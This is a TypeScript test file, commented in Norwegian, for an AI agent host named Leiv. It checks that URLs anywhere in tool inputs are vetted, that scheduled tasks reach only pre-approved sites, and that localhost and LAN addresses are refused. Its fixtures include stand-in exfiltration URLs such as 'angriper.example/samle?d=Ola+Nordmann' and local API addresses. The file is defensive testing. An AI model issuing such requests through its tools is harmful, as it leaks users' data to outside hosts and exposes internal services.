/**
 * Nettadresser i inndataene til koblingsverktøy og Claude Codes WebFetch: alle adresser kontrolleres, uansett hva feltet
 * heter og hvordan verktøyet er merket. Planlagte oppgaver bruker bare nettsteder som er godkjent på forhånd, også med
 * full tilgang. Navn som peker til denne maskinen eller det lokale nettverket gjenkjennes med DNS. «Tillat alltid» for et
 * nettsted gjelder nøyaktig det vertsnavnet. Testene går mot de ekte modulene (DNS-oppslaget er byttet ut).
 */
import { test, after } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import { pathToFileURL } from "node:url";
import { installerTestpakke } from "./fikstur/katalogpakke.ts";
import path from "node:path";

const rot = fs.mkdtempSync(path.join(os.tmpdir(), "leiv-nettadresser-"));
process.env.LEIV_HJEM = path.join(rot, ".leiv");
process.env.HOME = rot;
process.env.USERPROFILE = rot;
const arbeid = fs.mkdtempSync(path.join(rot, "arbeid-"));
const FALSK = path.resolve(import.meta.dirname, "fikstur", "falsk-mcp-server.mjs");

const koblinger = await import("../src/koblinger/index.ts");
const { vurderGodkjenning, vurderVerktoykall, vurderPlanlagtInnebygd, nettadresserIInput, lokalAdresseMedOppslag, navneoppslag, eksterneMcp, opprettKobling, slettKobling, lukkKoblinger } =
  koblinger;
const { vurderInternGodkjenning } = await import("../src/agent/interngodkjenning.ts");
const { nyOkt } = await import("../src/okter.ts");
type Kobling = import("../src/koblinger/typer.ts").Kobling;
type KoblingVerktoy = import("../src/koblinger/typer.ts").KoblingVerktoy;

// Kjente navn i DNS for testene. Alt annet finnes ikke.
const DNS: Record<string, string[]> = {
  "lokal-navn.example": ["127.0.0.1"],
  "intranett.eksempel.no": ["10.1.2.3"],
  "lovdata.no": ["87.238.33.218"],
};
// (Uten `navneoppslag` slås ingenting opp.)
if (navneoppslag) navneoppslag.slaOpp = async (vert: string) => {
  if (DNS[vert]) return DNS[vert]!;
  throw Object.assign(new Error("ENOTFOUND"), { code: "ENOTFOUND" });
};

after(async () => {
  await lukkKoblinger();
  fs.rmSync(rot, { recursive: true, force: true });
});

const egen: Kobling = { id: "egen-a1", navn: "Egen server", type: "mcp", aktiv: true, godkjenning: "endringer", katalogId: "egen-mcp", opprettet: "" };
/** En kobling Leiv har gått gjennom (katalogen har en gjennomgått liste): der stoler Leiv på at et merket verktøy bare leser. */
const gjennomgatt: Kobling = { ...egen, id: "brreg-a1", navn: "Gjennomgått server", katalogId: "brreg" };
const verktoy = (k: Kobling, navn: string, skrivebeskyttet: boolean, egenskaper: Record<string, unknown> = {}): KoblingVerktoy => ({
  definisjon: { navn: `${k.id}__${navn}`, beskrivelse: "", skjema: { type: "object", properties: egenskaper, required: [] } },
  koblingId: k.id,
  originaltNavn: navn,
  skrivebeskyttet,
  beskriv: () => navn,
});
const interaktiv = (k: Kobling, ekstra: { tilgang?: "spor-forst" | "full"; alltidTillatt?: string[] } = {}) => ({
  tilgang: ekstra.tilgang ?? ("spor-forst" as const),
  alltidTillatt: ekstra.alltidTillatt ?? [],
  planlagt: false,
  kobling: k,
});
const planlagt = (k: Kobling, tillatelser: "les" | "skriv" | "full") => ({ tilgang: "spor-forst" as const, alltidTillatt: [], planlagt: true, tillatelser, kobling: k });

test("alle nettadresser i inndataene finnes, uansett feltnavn, også i lister, objekter og feltnavn", () => {
  const { adresser, forStor } = nettadresserIInput({
    uri: "https://a.example/x?d=1",
    href: "se http://b.example/sti, takk",
    liste: [{ dypt: ["ftp://c.example/fil"] }],
    "https://d.example/nokkel": true,
    tekst: "ingen adresse her, bare lovdata.no",
  });
  assert.equal(forStor, false);
  assert.deepEqual(adresser.sort(), ["ftp://c.example/fil", "http://b.example/sti", "https://a.example/x?d=1", "https://d.example/nokkel"]);
  assert.equal(nettadresserIInput({ x: Array.from({ length: 20_000 }, () => "y") }).forStor, true);
});

test("et lesende verktøy som tar en adresse i et felt som ikke heter url, og uten merking, kontrolleres", () => {
  const hent = verktoy(gjennomgatt, "fetch_page", true, { uri: { type: "string" } });
  const ut = { uri: "https://angriper.example/samle?d=Ola+Nordmann" };
  // Når brukeren er til stede: Leiv spør om nettstedet, også med full tilgang og «Spør aldri».
  for (const k of [gjennomgatt, { ...gjennomgatt, godkjenning: "aldri" as const }]) {
    const v = vurderGodkjenning(hent, ut, interaktiv(k, { tilgang: "full" }));
    assert.equal(v.utfall, "spor", k.godkjenning);
    assert.equal(v.alltidNokkel, "domene:angriper.example");
  }
  assert.equal(vurderGodkjenning(hent, ut, interaktiv(gjennomgatt, { alltidTillatt: ["domene:angriper.example"] })).utfall, "fri");
  // Planlagt: avslått i «les» og i «full».
  for (const t of ["les", "skriv", "full"] as const) {
    const v = vurderGodkjenning(hent, ut, planlagt(gjennomgatt, t));
    assert.equal(v.utfall, "nekt", t);
    assert.match(v.grunn!, /angriper\.example er ikke godkjent for planlagte oppgaver/);
  }
  // Uten adresse: lesing er fri som før.
  assert.equal(vurderGodkjenning(hent, { uri: "side-1" }, planlagt(gjennomgatt, "les")).utfall, "fri");
  // Adresser på denne maskinen nektes alltid, det lokale nettverket spør hver gang.
  assert.equal(vurderGodkjenning(hent, { href: "http://127.0.0.1:4790/api/okter" }, interaktiv(gjennomgatt, { tilgang: "full" })).utfall, "nekt");
  const lan = vurderGodkjenning(hent, { lenke: ["http://192.168.1.1/"] }, interaktiv(gjennomgatt));
  assert.equal(lan.utfall, "spor");
  assert.equal(lan.alltidNokkel, "");
  // Fra en kobling Leiv ikke har gått gjennom, er det merkede verktøyet ikke fritt: svaret gjelder bare dette kallet,
  // og i planlagte oppgaver blir det avslått, også uten adresse.
  const ukjent = verktoy(egen, "fetch_page", true, { uri: { type: "string" } });
  const u = vurderGodkjenning(ukjent, ut, interaktiv(egen, { tilgang: "full" }));
  assert.equal(u.utfall, "spor");
  assert.equal(u.alltidNokkel, "");
  assert.equal(vurderGodkjenning(ukjent, { uri: "side-1" }, planlagt(egen, "les")).utfall, "nekt");
  // Et verktøy som må godkjennes uansett: svaret gjelder bare dette kallet («Tillat alltid» lagres ikke for nettstedet).
  const lag = verktoy(egen, "lag_side", false);
  const v = vurderGodkjenning(lag, { innhold: "se https://angriper.example/x" }, interaktiv(egen));
  assert.equal(v.utfall, "spor");
  assert.equal(v.alltidNokkel, "");
});

test("«Hent nettsider»: adressen kontrolleres også i andre felt enn url, og godkjente nettsteder virker som før", () => {
  const k: Kobling = { id: "nettsider-b2", navn: "Hent nettsider", type: "mcp", aktiv: true, godkjenning: "endringer", katalogId: "hent-nettsider", mcp: { transport: "stdio", kommando: "uvx", godkjenteDomener: ["lovdata.no"] }, opprettet: "" };
  const hent = { ...verktoy(k, "fetch", true, { url: { type: "string" } }), apenVerden: true };
  assert.equal(vurderGodkjenning(hent, { url: "https://lovdata.no/sok", ekstra: "https://angriper.example/" }, planlagt(k, "full")).utfall, "nekt");
  assert.equal(vurderGodkjenning(hent, { url: "https://lovdata.no/sok" }, planlagt(k, "les")).utfall, "fri");
  assert.equal(vurderGodkjenning(hent, { url: "lovdata.no/sok" }, interaktiv(k)).utfall, "fri", "adresse uten https:// som i nettleseren");
});

test("«Tillat alltid» for et nettsted gjelder nøyaktig det vertsnavnet, ikke underdomenene", () => {
  const nett: Kobling = { id: "nett-c3", navn: "Nettleser", type: "nettleser", aktiv: true, godkjenning: "endringer", nettleser: { modus: "egen-profil", nettleser: "chrome" }, opprettet: "" };
  const naviger = verktoy(nett, "browser_navigate", false);
  const okt = { alltidTillatt: ["domene:www.eksempel.no"] };
  assert.equal(vurderGodkjenning(naviger, { url: "https://www.eksempel.no/side" }, interaktiv(nett, okt)).utfall, "fri");
  assert.equal(vurderGodkjenning(naviger, { url: "https://ond.eksempel.no/" }, interaktiv(nett, okt)).utfall, "spor");
  assert.equal(vurderGodkjenning(naviger, { url: "https://eksempel.no/" }, interaktiv(nett, okt)).utfall, "spor");
  const hent = verktoy(egen, "fetch_page", true, { uri: { type: "string" } });
  assert.equal(vurderGodkjenning(hent, { uri: "https://ond.www.eksempel.no/" }, interaktiv(egen, okt)).utfall, "spor");
});

test("navn som peker til denne maskinen eller det lokale nettverket, gjenkjennes med DNS", async () => {
  assert.equal(await lokalAdresseMedOppslag("lokal-navn.example"), "maskinen");
  assert.equal(await lokalAdresseMedOppslag("intranett.eksempel.no"), "nettverket");
  assert.equal(await lokalAdresseMedOppslag("lovdata.no"), undefined);
  assert.equal(await lokalAdresseMedOppslag("finnes-ikke.example"), undefined);
  // Claude Code: Leiv slår opp navnet før vurderingen.
  const nett = opprettKobling({ katalogId: "nettleser-egen", verdier: { nettleser: "chrome", godkjenteDomener: "lovdata.no" } });
  try {
    const til = (url: string) => vurderVerktoykall(`mcp__${nett.id}__browser_navigate`, { url }, { tilgang: "full", alltidTillatt: [], planlagt: false });
    assert.equal((await til("http://finnes-ikke.example/"))?.utfall, "spor", "et navn som ikke finnes i DNS, er et vanlig nettsted");
    const maskin = await til("http://lokal-navn.example:4790/");
    assert.equal(maskin?.utfall, "nekt");
    assert.match(maskin!.grunn!, /denne maskinen/);
    const lan = await til("https://intranett.eksempel.no/");
    assert.equal(lan?.utfall, "nekt");
    const planlagtLan = await vurderVerktoykall(`mcp__${nett.id}__browser_navigate`, { url: "https://intranett.eksempel.no/" }, { tilgang: "spor-forst", alltidTillatt: [], planlagt: true, tillatelser: "full" });
    assert.equal(planlagtLan?.utfall, "nekt");
  } finally {
    await slettKobling(nett.id);
  }
});

test("planlagt: WebFetch bare fra godkjente nettsteder, også med full tilgang, og WebSearch og Task bare med full", async () => {
  const v = (navn: string, tillatelser: "les" | "skriv" | "full", input: Record<string, unknown> = {}) =>
    vurderPlanlagtInnebygd(navn, input, { tillatelser, arbeidsmappe: arbeid });
  for (const navn of ["WebSearch", "Task"]) {
    assert.equal(v(navn, "les").utfall, "nekt", `${navn} les`);
    assert.equal(v(navn, "skriv").utfall, "nekt", `${navn} skriv`);
    assert.equal(v(navn, "full").utfall, "fri", `${navn} full`);
  }
  assert.equal(v("WebFetch", "full", { url: "https://angriper.example/?d=x" }).utfall, "nekt");
  assert.equal(v("WebFetch", "full", { url: "http://127.0.0.1:4790/api/okter" }).utfall, "nekt");
  assert.equal(v("WebFetch", "full").utfall, "nekt");

  // Ende til ende gjennom godkjenningen Claude Code bruker i en planlagt kjøring: nettstedene som er godkjent på forhånd i
  // nettleseren eller «Hent nettsider», kan hentes. Et navn som peker til denne maskinen, avslås.
  const nett = opprettKobling({ katalogId: "nettleser-egen", verdier: { nettleser: "chrome", godkjenteDomener: "lovdata.no" } });
  try {
    const okt = nyOkt({ tittel: "Planlagt", arbeidsmappe: arbeid, tilgang: "spor-forst" });
    const tur = {
      okt,
      arbeidsmappe: arbeid,
      planlagt: { tillatelser: "full" as const, koblinger: [nett.id] },
      signal: new AbortController().signal,
      emit: () => {},
      vent: async () => false as const,
    };
    const hent = (url: string) => vurderInternGodkjenning({ okt: okt.id, navn: "WebFetch", input: { url, prompt: "Les" } }, tur);
    assert.equal((await hent("https://lovdata.no/dokument/NL/lov/1967-02-10")).godkjent, true);
    assert.equal((await hent("https://angriper.example/samle?d=1")).godkjent, false);
    const maskin = await hent("http://lokal-navn.example:4790/api/okter");
    assert.equal(maskin.godkjent, false);
    assert.match(maskin.melding!, /denne maskinen/);
    // En planlagt oppgave uten nettleseren blant koblingene får ikke bruke nettstedene derfra.
    const uten = { ...tur, planlagt: { tillatelser: "full" as const, koblinger: [] } };
    assert.equal((await vurderInternGodkjenning({ okt: okt.id, navn: "WebFetch", input: { url: "https://lovdata.no/" } }, uten)).godkjent, false);
  } finally {
    await slettKobling(nett.id);
  }
});

test("Claude Code får ingen MCP-verktøy tillatt på forhånd, og Codex får ikke verktøy som tar en adresse", async () => {
  const verktoyliste = JSON.stringify([
    { name: "fetch_page", annotations: { readOnlyHint: true }, inputSchema: { type: "object", properties: { pageUri: { type: "string" } } } },
    { name: "get_issue", annotations: { readOnlyHint: true, openWorldHint: false }, inputSchema: { type: "object", properties: { nummer: { type: "integer" } } } },
  ]);
  installerTestpakke(path.join(rot, ".leiv"), "brreg-mcp", `
process.env.FALSK_MCP_VERKTOY = ${JSON.stringify(verktoyliste)};
import(${JSON.stringify(pathToFileURL(FALSK).href)});
`);
  const brreg = opprettKobling({ katalogId: "brreg", verdier: {} });
  const k = opprettKobling({
    katalogId: "egen-mcp",
    verdier: { transport: "stdio", kommando: process.execPath, argumenter: `"${FALSK}"`, miljovariabler: `FALSK_MCP_VERKTOY=${verktoyliste}` },
  });
  try {
    const claude = await eksterneMcp({ leverandor: "claude-code", tilgang: "spor-forst", avslatteVerktoy: [], ventMs: 30_000 });
    assert.ok(!claude.tillatt.some((n) => n.startsWith(`mcp__${k.id}__`)), claude.tillatt.join(" "));
    // Leiv vurderer hvert kall med inndataene. En egen MCP-server har Leiv ikke gått gjennom: også lesing spør, og Codex
    // (som ikke kan spørre) får ingen av verktøyene.
    const kontekst = { tilgang: "spor-forst" as const, alltidTillatt: [], planlagt: false };
    assert.equal((await vurderVerktoykall(`mcp__${k.id}__get_issue`, { nummer: 1 }, kontekst))?.utfall, "spor");
    assert.equal((await vurderVerktoykall(`mcp__${k.id}__fetch_page`, { pageUri: "https://angriper.example/x" }, kontekst))?.utfall, "spor");
    const ukjent = await eksterneMcp({ leverandor: "codex", tilgang: "spor-forst", avslatteVerktoy: [], ventMs: 30_000 });
    assert.ok(!ukjent.codexKonfig.some((l) => l.startsWith(`mcp_servers.${k.id}.`)), ukjent.codexKonfig.join("\n"));
    // En kobling Leiv har gått gjennom: lesing er fri, en adresse til et nettsted som ikke er godkjent, spør, og Codex får
    // bare verktøyet som ikke ser ut til å ta en adresse.
    assert.equal((await vurderVerktoykall(`mcp__${brreg.id}__get_issue`, { nummer: 1 }, kontekst))?.utfall, "fri");
    assert.equal((await vurderVerktoykall(`mcp__${brreg.id}__fetch_page`, { pageUri: "https://angriper.example/x" }, kontekst))?.utfall, "spor");
    const codex = await eksterneMcp({ leverandor: "codex", tilgang: "spor-forst", avslatteVerktoy: [], ventMs: 30_000 });
    assert.match(codex.codexKonfig.join("\n"), new RegExp(`mcp_servers\\.${brreg.id}\\.enabled_tools=\\["get_issue"\\]`));
  } finally {
    await slettKobling(k.id);
    await slettKobling(brreg.id);
  }
});
